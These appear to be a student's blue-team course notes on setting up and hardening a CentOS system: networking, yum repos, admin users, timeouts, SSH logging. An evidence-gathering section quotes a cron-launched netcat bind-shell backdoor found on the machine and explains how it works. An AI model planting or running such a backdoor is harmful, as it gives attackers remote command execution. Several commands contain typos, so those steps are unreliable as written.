# Networking
## Manual
Edit `/etc/syscofig/network-scripts/ifcfg-eth0` with the appropriate values.

`sudo systemctl restart network`

## Using a network manager
CentOS has the network manager NetworkManager built-in, which has the command line tool `nmcli`. The ethernet interface is `eth0`.

To add a new connection:
1. `nmcli conn add type ethernet ifname eth0 con-name Wired ipv4.method manual ipv4.addresses 10.51.20.10/24 ipv4.gateway 10.51.20.1 ipv4.dns 10.2.1.11,10.2.1.12`
The device is set not to be managed by NetworkManager, so to connect with this new connection profile:
2. Edit `/etc/sysconfig/network-scripts/ifcfg-eth0`, and change `NM_Controlled` to `yes`.
3. `sudo systemctl restart network`
The interface will now be managed by NetworkManager, and automatically connect with the `Wired` connection profile.

# Package Manager
The repositories for `yum` use an archive for version 4.9, and not version 7. One can replace the repos with the following commands, but be sure NOT to run `sudo yum update` as `yum` makes no distinction between `update` and `upgrade`. 

1. Clone this repository into a convenient folder to get access to all the correct repo files. `git clone https://github.com/Phabbits/CNIT470/`
3. `sudo mv /etc/yum.repos.d /etc/yum.repos.d.old`
4. `sudo cp -r CNIT470/yum.repos.d /etc/yum.repos.d`
5. You may check it works with `sudo yum update`, just be sure to answer `n` to the question whether to update.

# Add Administrative User
Following this, there are only two commands needed to run when signed in as `blueteam`.
1. `sudo adduser _username_`
2. `sudo passwd _username_`
3. `sudo usermod -aG wheel _username_`
To check root privileges, sign in as `_username_` and run `sudo ls -la /root`

To ensure we don't accidentally use the previously logged in person's account, add an account timeout:
1. edit `~/.bash_profile` and add `TMOUT=300` to set the timeout to 5 minutes (300 seconds)
2. `source ~/.bash_profile`

# Evidence gathering
Uses cronie for task scheduling

`/tmp/f`
From checking `journalctl` we can see that every minute a cron job is ran which does the following command:

` (   rm -f /tmp/f; mkfifo /tmp/f ; cat /tmp/f | /bin/sh -i 2>&1 | nc -l -p 9999 > /tmp/f) `

`/tmp/f` is a [named pipe](https://www.howtoforge.com/linux-mkfifo-command/).
`nc` is a [utility for sending raw data](https://www.computerhope.com/unix/nc.htm) over a network.
`nc -l` is used to listen for a connection, and according to Computer Hope, it is an error to use it with `-p`. The command should probably look like `nc -l 9999`.

`/bin/sh -i` opens an interactive shell. The `2>&1` combines `stderr` and `stdout` into `stdout` per [Stack](https://stackoverflow.com/questions/818255/in-the-shell-what-does-21-mean).

According to [Computer Hope](https://www.computerhope.com/unix/nc.htm), this line allows anyone connected to execute arbitrary commands.

## `/usr/sbin`
Executables used for maintenance and system administration

# NTP
`sudo datetimectl set-timezone America/Indiana/Indianapolis`

# Better user logging
Changed vim color by adding `.vimrc` with `:color desert` to `/etc/root` and `~/`.

Edit `/etc/pam.d/login/` added `session  required  pam_mkhomedir.so skel=/etc/skel/ umask=0022`.

# SSH
Edit `/etc/ssh/sshd_config` uncomment `LOGLEVEL` set to `VERBOSE`.

`sudo systemctl restart ssh`